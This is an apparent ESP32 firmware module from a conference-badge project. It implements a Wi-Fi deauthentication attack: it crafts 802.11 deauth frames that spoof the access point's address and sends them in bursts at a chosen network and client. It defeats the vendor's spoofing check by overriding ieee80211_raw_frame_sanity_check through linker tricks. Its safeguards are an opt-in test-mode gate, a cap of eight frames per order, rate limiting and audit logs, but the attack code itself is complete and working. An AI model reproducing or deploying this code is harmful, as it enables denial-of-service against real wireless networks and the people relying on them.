// mod/deauth — deauthentication TX proof-of-concept (ARCHITECTURE §2.4, CLAUDE.md #3).
// This is a WEAPON-SHAPED feature shipped DISABLED behind a hard ethics gate, per project
// intent (DEFCON Goons monitor the venue): it is a proof-of-concept control, never an
// auto-firing tool.
//
//   * HARD GATE: refuses to transmit unless CFG_DEAUTH_TEST_MODE == true. The flag defaults
//     false, is per-session, and is the same ethics model as badusb's arm gate — NEVER
//     weaken it. No scan-then-attack: a target BSSID/client/channel must arrive EXPLICITLY
//     as a CMD_DEAUTH_FIRE order (from the phone via ble_bridge). The module never picks a
//     target itself.
//   * BOUNDED: each order sends at most DEAUTH_MAX_BURST frames; orders are rate-limited.
//   * AUDITED: every burst self-logs (target, count, tx result) as a WARN line.
//
// Radio: requests a short high-priority RADIO_WIFI_RAWTX slice; the burst is transmitted
// inside the slice callback on Core 0 (TX timing), orchestration/gating on Core 1. Delete
// this file + its registry line and the capability is physically gone.
#include <Arduino.h>
#include <string.h>
#include "esp_wifi.h"
#include "esp_rom_sys.h"
#include "esp_log.h"
#include "core/module.h"
#include "core/bus.h"
#include "core/config.h"
#include "core/radio.h"

// ---- BENCH ONLY: prove the TX path without a phone. Auto-fires a few orders at a FAKE,
// non-existent locally-administered BSSID (disrupts nothing real) and forces the gate for
// the harness. MUST be undefined in any shipped build — leave commented out.
// #define BEE_DEAUTH_BENCH 1

static const char* TAG = "deauth";

// The IDF WiFi stack runs a sanity check on esp_wifi_80211_tx that REJECTS frames whose
// source address isn't the interface MAC (surfaces as ESP_ERR_INVALID_ARG) — this is what
// blocks spoofed deauth (addr2 = victim BSSID). The check lives in the precompiled
// libnet80211; --wrap can't catch its intra-archive call, so platformio.ini links
// `-Wl,--allow-multiple-definition` and this strong override wins by link order (our object
// precedes the archive), returning 0 (=pass) for every raw frame. That is what makes ESP32
// deauth physically possible; the ethics gate (test_mode) is what keeps it from firing.
// NOTE: the linker flag in platformio.ini is paired with THIS module — remove it if
// mod/deauth is deleted.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

// ---- tunables ---------------------------------------------------------------
#define DEAUTH_MAX_BURST  8       // frames per order (bounded)
#define DEAUTH_RATE_MS    500     // min spacing between accepted orders
#define DEAUTH_REASON     7       // 802.11 reason: class-3 frame from nonassociated STA
#define DEAUTH_PRIO       13      // > pcap(12)/wifi_enum(10): a short slice preempts sniffers
#define DEAUTH_DWELL_MS   40      // brief raw-TX slice
#define DEAUTH_GAP_US     1000    // spacing between frames within a burst

static QueueHandle_t s_sub;
static TaskHandle_t  s_task;
static lease_id_t    s_lease = RADIO_LEASE_INVALID;

// the frame prepared by the Core-1 task, transmitted by the Core-0 slice cb
static uint8_t       s_frame[26];
static volatile uint8_t s_frames;       // how many to send this burst

// counters (status())
static uint32_t s_tx_ok, s_tx_err, s_refused, s_rate_limited, s_orders;
static uint32_t s_last_fire_ms;
static volatile int32_t s_last_err;     // last non-OK esp_wifi_80211_tx result

static bool gate_open(void) {
  return config_get_bool(CFG_DEAUTH_TEST_MODE, false);   // hard ethics gate (default closed)
}

// Build an 802.11 deauthentication frame (26 B): FC, dur, addr1/2/3, seq, reason.
static void build_frame(const uint8_t* client, const uint8_t* bssid) {
  uint8_t* f = s_frame;
  f[0] = 0xC0; f[1] = 0x00;             // type/subtype = deauth, flags 0
  f[2] = 0x00; f[3] = 0x00;             // duration
  memcpy(&f[4],  client, 6);            // addr1 = destination (victim STA / broadcast)
  memcpy(&f[10], bssid,  6);            // addr2 = source (spoofed AP)
  memcpy(&f[16], bssid,  6);            // addr3 = BSSID
  f[22] = 0x00; f[23] = 0x00;           // seq (stack overwrites when en_sys_seq)
  f[24] = DEAUTH_REASON; f[25] = 0x00;  // reason code (LE)
}

// ---- Core-0: transmit the burst inside the granted RAWTX slice ---------------
static void tx_slice(radio_mode_t, uint8_t, uint32_t, void*) {
  uint8_t n = s_frames;
  for (uint8_t i = 0; i < n; i++) {
    esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, s_frame, sizeof(s_frame), false);
    if (e == ESP_OK) s_tx_ok++; else { s_tx_err++; s_last_err = e; }
    esp_rom_delay_us(DEAUTH_GAP_US);
  }
  s_frames = 0;
  TaskHandle_t t = s_task;              // snapshot: deauth_stop may null it concurrently
  if (t) xTaskNotifyGive(t);            // burst done → task releases the lease
}

// ---- Core-1: gate, bound, log, and drive one order --------------------------
static void do_fire(const deauth_cmd_t* t) {
  s_orders++;
  uint32_t now = millis();
  if (!gate_open()) {
    s_refused++;
    ESP_LOGW(TAG, "REFUSED: deauth.test_mode is OFF (ethics gate)");
    return;
  }
  if (s_last_fire_ms && now - s_last_fire_ms < DEAUTH_RATE_MS) {
    s_rate_limited++;
    ESP_LOGW(TAG, "rate-limited (order %ums after last)", now - s_last_fire_ms);
    return;
  }
  uint8_t count = t->count ? t->count : DEAUTH_MAX_BURST;
  if (count > DEAUTH_MAX_BURST) count = DEAUTH_MAX_BURST;
  build_frame(t->client, t->bssid);
  s_frames = count;
  s_last_fire_ms = now;

  // AUDIT LINE — every burst is logged.
  ESP_LOGW(TAG, "TX deauth bssid=%02X:%02X:%02X:%02X:%02X:%02X -> %02X:%02X:%02X:%02X:%02X:%02X "
           "ch=%u n=%u reason=%u",
           t->bssid[0], t->bssid[1], t->bssid[2], t->bssid[3], t->bssid[4], t->bssid[5],
           t->client[0], t->client[1], t->client[2], t->client[3], t->client[4], t->client[5],
           t->channel, count, DEAUTH_REASON);

  uint8_t ch = t->channel ? t->channel : radio_home_channel();
  // Drop any stale notification from a prior order so this take can't return early on it.
  xTaskNotifyStateClear(NULL);
  s_lease = radio_request(RADIO_WIFI_RAWTX, ch, DEAUTH_DWELL_MS, DEAUTH_PRIO, tx_slice, nullptr);
  if (s_lease == RADIO_LEASE_INVALID) { ESP_LOGE(TAG, "no lease"); s_frames = 0; return; }
  // Timeout must exceed the worst-case wait for the slice: a full superframe (MESH + WiFi
  // window) can precede our RAWTX slice even at DEAUTH_PRIO. 2 s leaves generous margin.
  if (ulTaskNotifyTake(pdTRUE, pdMS_TO_TICKS(2000)) == 0) {
    s_frames = 0;                                    // a late slice now sends nothing
    ESP_LOGW(TAG, "TX slice did not complete in time — burst may not have transmitted");
  }
  radio_release(s_lease); s_lease = RADIO_LEASE_INVALID;
}

static void deauth_task(void*) {
#ifdef BEE_DEAUTH_BENCH
  // Bench harness: fire a burst at a FAKE BSSID (02:00:00:BE:EE:01 — locally administered,
  // no such AP exists), then two rapid orders (expect rate-limit), then one more after the
  // window. Proves TX path + bounded burst + rate limit without disrupting any real network.
  vTaskDelay(pdMS_TO_TICKS(6000));
  deauth_cmd_t t = { CMD_DEAUTH_FIRE,
                     {0x02,0x00,0x00,0xBE,0xEE,0x01},          // fake bssid
                     {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF},          // broadcast victim
                     radio_home_channel(), DEAUTH_MAX_BURST };
  do_fire(&t);
  do_fire(&t);                                     // < DEAUTH_RATE_MS → rate-limited
  do_fire(&t);                                     // < DEAUTH_RATE_MS → rate-limited
  vTaskDelay(pdMS_TO_TICKS(700));
  do_fire(&t);                                     // window elapsed → accepted
#endif
  for (;;) {
    evt_t e;
    if (xQueueReceive(s_sub, &e, portMAX_DELAY) != pdTRUE) continue;
    if (e.topic & TOPIC_COMMAND && e.u.command.op == CMD_DEAUTH_FIRE)
      do_fire(&e.u.deauth);
  }
}

// ---- module vtable ----------------------------------------------------------
static bool deauth_init(void) {
  s_sub = bus_subscribe(TOPIC_COMMAND, 8);
  if (!s_sub) { ESP_LOGE(TAG, "bus_subscribe failed"); return false; }
  // PER-SESSION ethics gate: never let test_mode survive a power-cycle (a unit armed on the
  // bench then handed out must boot disarmed). Clear only when actually set, to spare flash.
  if (config_get_bool(CFG_DEAUTH_TEST_MODE, false)) config_set_bool(CFG_DEAUTH_TEST_MODE, false);
  return true;
}

static void deauth_start(void) {
  xTaskCreatePinnedToCore(deauth_task, "deauth", 4096, NULL, 6, &s_task, 1);
  ESP_LOGI(TAG, "ready (disabled; gate=deauth.test_mode)");
}

static void deauth_stop(void) {
  s_frames = 0;                                        // quiesce: a live slice cb sends nothing
  if (s_lease != RADIO_LEASE_INVALID) { radio_release(s_lease); s_lease = RADIO_LEASE_INVALID; }
  TaskHandle_t t = s_task; s_task = nullptr;           // null before delete so a late cb's
  if (t) vTaskDelete(t);                               // xTaskNotifyGive(s_task) can't race
}

static cJSON* deauth_status(void) {
  cJSON* j = cJSON_CreateObject();
  cJSON_AddBoolToObject(j,   "armed", gate_open());
  cJSON_AddNumberToObject(j, "ord",   s_orders);        // orders received
  cJSON_AddNumberToObject(j, "txok",  s_tx_ok);         // frames esp_wifi accepted
  cJSON_AddNumberToObject(j, "txer",  s_tx_err);        // frames rejected
  cJSON_AddNumberToObject(j, "refus", s_refused);       // blocked by ethics gate
  cJSON_AddNumberToObject(j, "rlim",  s_rate_limited);  // blocked by rate limit
  cJSON_AddStringToObject(j, "lerr",  esp_err_to_name((esp_err_t)s_last_err));
  return j;
}

extern const bee_module_t mod_deauth;
const bee_module_t mod_deauth = {
  "deauth",
  CAP_RADIO_WIFI,
  deauth_init, deauth_start, deauth_stop, nullptr, deauth_status,
};
